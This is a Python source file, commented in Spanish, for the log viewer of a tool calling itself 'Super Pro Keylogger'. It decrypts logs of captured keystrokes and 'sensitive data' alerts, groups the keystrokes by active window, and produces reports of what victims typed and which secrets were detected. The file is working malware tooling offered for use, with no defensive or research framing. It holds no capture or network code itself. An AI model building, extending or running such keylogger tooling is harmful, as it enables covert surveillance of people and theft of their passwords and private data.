#!/usr/bin/env python3
"""
👁️ VISOR DE LOGS - Super Pro Keylogger
Visor avanzado para descifrar y analizar los logs capturados
"""

import os
import json
import sys
from datetime import datetime
from cryptography.fernet import Fernet
import argparse
from typing import List, Dict

class LogViewer:
    """👁️ Visor profesional de logs encriptados"""
    
    def __init__(self, log_dir: str = "logs"):
        self.log_dir = log_dir
        self.cipher_suite = self.load_cipher()
        
    def load_cipher(self) -> Fernet:
        """🔐 Cargar cipher para desencriptación"""
        key_file = os.path.join(self.log_dir, ".key")
        
        if not os.path.exists(key_file):
            print(f"❌ Archivo de clave no encontrado: {key_file}")
            sys.exit(1)
            
        with open(key_file, 'rb') as f:
            key = f.read()
        
        return Fernet(key)
    
    def decrypt_log_file(self, file_path: str) -> List[Dict]:
        """🔓 Desencriptar archivo de logs"""
        if not os.path.exists(file_path):
            print(f"❌ Archivo no encontrado: {file_path}")
            return []
        
        decrypted_entries = []
        
        try:
            with open(file_path, 'rb') as f:
                for line in f:
                    line = line.strip()
                    if line:
                        try:
                            decrypted_data = self.cipher_suite.decrypt(line)
                            entry = json.loads(decrypted_data.decode())
                            decrypted_entries.append(entry)
                        except Exception as e:
                            print(f"⚠️ Error desencriptando línea: {e}")
                            continue
        except Exception as e:
            print(f"❌ Error leyendo archivo: {e}")
            return []
        
        return decrypted_entries
    
    def view_keystrokes(self, limit: int = 100):
        """⌨️ Ver pulsaciones de teclas"""
        print("⌨️ PULSACIONES CAPTURADAS")
        print("=" * 60)
        
        encrypted_file = os.path.join(self.log_dir, "encrypted_keys.log")
        entries = self.decrypt_log_file(encrypted_file)
        
        if not entries:
            print("📭 No hay pulsaciones registradas aún")
            return
        
        # Mostrar las últimas entradas
        recent_entries = entries[-limit:] if len(entries) > limit else entries
        
        print(f"📊 Mostrando las últimas {len(recent_entries)} de {len(entries)} pulsaciones:\n")
        
        current_session = ""
        for entry in recent_entries:
            timestamp = entry.get('timestamp', '')
            key = entry.get('key', '')
            window = entry.get('window', 'Unknown')
            
            # Formatear timestamp
            try:
                dt = datetime.fromisoformat(timestamp.replace('Z', '+00:00'))
                time_str = dt.strftime('%H:%M:%S')
            except:
                time_str = timestamp[:8] if len(timestamp) > 8 else timestamp
            
            # Agrupar por ventana
            if window != current_session:
                current_session = window
                print(f"\n🪟 [{time_str}] Ventana: {window}")
                print("-" * 50)
            
            # Mostrar tecla con formato
            if len(key) == 1:
                print(key, end='')
            else:
                print(f"[{key}]", end='')
        
        print("\n" + "=" * 60)
    
    def view_sensitive_alerts(self):
        """🚨 Ver alertas de datos sensibles"""
        print("🚨 DATOS SENSIBLES DETECTADOS")
        print("=" * 60)
        
        sensitive_file = os.path.join(self.log_dir, "sensitive_alerts.log")
        entries = self.decrypt_log_file(sensitive_file)
        
        if not entries:
            print("✅ No se han detectado datos sensibles")
            return
        
        for i, entry in enumerate(entries, 1):
            timestamp = entry.get('timestamp', '')
            sensitive_data = entry.get('sensitive_data', {})
            context = entry.get('context', '')
            severity = entry.get('severity', 'MEDIUM')
            
            # Formatear timestamp
            try:
                dt = datetime.fromisoformat(timestamp.replace('Z', '+00:00'))
                time_str = dt.strftime('%Y-%m-%d %H:%M:%S')
            except:
                time_str = timestamp
            
            print(f"🚨 ALERTA #{i} - {severity}")
            print(f"⏰ Tiempo: {time_str}")
            print(f"📝 Contexto: {context}")
            print("🔍 Datos detectados:")
            
            for category, items in sensitive_data.items():
                print(f"   📋 {category.upper()}: {', '.join(items)}")
            
            print("-" * 60)
    
    def generate_readable_report(self, output_file: str = "report_readable.txt"):
        """📄 Generar reporte legible"""
        print(f"📄 Generando reporte legible: {output_file}")
        
        keystroke_file = os.path.join(self.log_dir, "encrypted_keys.log")
        sensitive_file = os.path.join(self.log_dir, "sensitive_alerts.log")
        
        keystrokes = self.decrypt_log_file(keystroke_file)
        sensitive_alerts = self.decrypt_log_file(sensitive_file)
        
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write("🔥 SUPER PRO KEYLOGGER - REPORTE COMPLETO 🔥\n")
            f.write("=" * 80 + "\n\n")
            f.write(f"📅 Generado: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"📊 Total de pulsaciones: {len(keystrokes)}\n")
            f.write(f"🚨 Alertas sensibles: {len(sensitive_alerts)}\n\n")
            
            # Resumen de datos sensibles
            if sensitive_alerts:
                f.write("🚨 RESUMEN DE DATOS SENSIBLES\n")
                f.write("-" * 40 + "\n")
                
                for i, alert in enumerate(sensitive_alerts, 1):
                    timestamp = alert.get('timestamp', '')
                    sensitive_data = alert.get('sensitive_data', {})
                    context = alert.get('context', '')
                    
                    try:
                        dt = datetime.fromisoformat(timestamp.replace('Z', '+00:00'))
                        time_str = dt.strftime('%Y-%m-%d %H:%M:%S')
                    except:
                        time_str = timestamp
                    
                    f.write(f"\nAlerta #{i} - {time_str}\n")
                    f.write(f"Contexto: {context}\n")
                    
                    for category, items in sensitive_data.items():
                        f.write(f"  {category}: {', '.join(items)}\n")
            
            # Log completo de teclas (últimas 1000)
            f.write(f"\n\n⌨️ REGISTRO COMPLETO DE PULSACIONES\n")
            f.write("-" * 40 + "\n\n")
            
            recent_keystrokes = keystrokes[-1000:] if len(keystrokes) > 1000 else keystrokes
            
            current_window = ""
            line_buffer = ""
            
            for entry in recent_keystrokes:
                window = entry.get('window', '')
                key = entry.get('key', '')
                timestamp = entry.get('timestamp', '')
                
                # Cambio de ventana
                if window != current_window:
                    if line_buffer:
                        f.write(line_buffer + "\n\n")
                        line_buffer = ""
                    
                    current_window = window
                    try:
                        dt = datetime.fromisoformat(timestamp.replace('Z', '+00:00'))
                        time_str = dt.strftime('%H:%M:%S')
                    except:
                        time_str = timestamp[:8] if len(timestamp) > 8 else timestamp
                    
                    f.write(f"[{time_str}] Ventana: {window}\n")
                    f.write("-" * 50 + "\n")
                
                # Agregar tecla al buffer
                if len(key) == 1:
                    line_buffer += key
                else:
                    line_buffer += f"[{key}]"
                
                # Salto de línea en teclas especiales
                if key in ['[ENTER]', '\n']:
                    f.write(line_buffer + "\n")
                    line_buffer = ""
            
            # Escribir buffer restante
            if line_buffer:
                f.write(line_buffer + "\n")
        
        print(f"✅ Reporte generado: {output_file}")
    
    def get_statistics(self):
        """📊 Obtener estadísticas"""
        keystroke_file = os.path.join(self.log_dir, "encrypted_keys.log")
        sensitive_file = os.path.join(self.log_dir, "sensitive_alerts.log")
        
        keystrokes = self.decrypt_log_file(keystroke_file)
        sensitive_alerts = self.decrypt_log_file(sensitive_file)
        
        stats = {
            'total_keystrokes': len(keystrokes),
            'sensitive_alerts': len(sensitive_alerts),
            'windows_tracked': len(set(entry.get('window', '') for entry in keystrokes)),
            'session_start': keystrokes[0].get('timestamp', '') if keystrokes else 'N/A',
            'session_end': keystrokes[-1].get('timestamp', '') if keystrokes else 'N/A'
        }
        
        return stats
    
    def show_statistics(self):
        """📈 Mostrar estadísticas"""
        print("📈 ESTADÍSTICAS DE SESIÓN")
        print("=" * 40)
        
        stats = self.get_statistics()
        
        print(f"⌨️  Total de pulsaciones: {stats['total_keystrokes']:,}")
        print(f"🚨 Alertas sensibles: {stats['sensitive_alerts']}")
        print(f"🪟 Ventanas rastreadas: {stats['windows_tracked']}")
        print(f"🕐 Inicio de sesión: {stats['session_start'][:19] if stats['session_start'] != 'N/A' else 'N/A'}")
        print(f"🕐 Fin de sesión: {stats['session_end'][:19] if stats['session_end'] != 'N/A' else 'N/A'}")
        
        print("=" * 40)


def main():
    """🎯 Función principal del visor"""
    parser = argparse.ArgumentParser(description='🔥 Super Pro Keylogger - Visor de Logs')
    parser.add_argument('--keys', '-k', action='store_true', help='Ver pulsaciones de teclas')
    parser.add_argument('--sensitive', '-s', action='store_true', help='Ver datos sensibles')
    parser.add_argument('--stats', action='store_true', help='Mostrar estadísticas')
    parser.add_argument('--report', '-r', action='store_true', help='Generar reporte legible')
    parser.add_argument('--limit', '-l', type=int, default=100, help='Límite de pulsaciones a mostrar')
    parser.add_argument('--all', '-a', action='store_true', help='Mostrar todo')
    
    args = parser.parse_args()
    
    print("🔥" * 20)
    print("👁️  SUPER PRO KEYLOGGER - VISOR DE LOGS 👁️")
    print("🔥" * 20)
    print()
    
    viewer = LogViewer()
    
    # Si no se especifica nada, mostrar menú
    if not any([args.keys, args.sensitive, args.stats, args.report, args.all]):
        print("📋 OPCIONES DISPONIBLES:")
        print("  --keys (-k)      Ver pulsaciones de teclas")
        print("  --sensitive (-s) Ver datos sensibles detectados")
        print("  --stats          Mostrar estadísticas")
        print("  --report (-r)    Generar reporte completo")
        print("  --all (-a)       Mostrar todo")
        print()
        print("Ejemplo: python3 log_viewer.py --keys --limit 50")
        return
    
    # Ejecutar opciones seleccionadas
    if args.all or args.stats:
        viewer.show_statistics()
        print()
    
    if args.all or args.sensitive:
        viewer.view_sensitive_alerts()
        print()
    
    if args.all or args.keys:
        viewer.view_keystrokes(args.limit)
        print()
    
    if args.all or args.report:
        viewer.generate_readable_report()


if __name__ == "__main__":
    main()
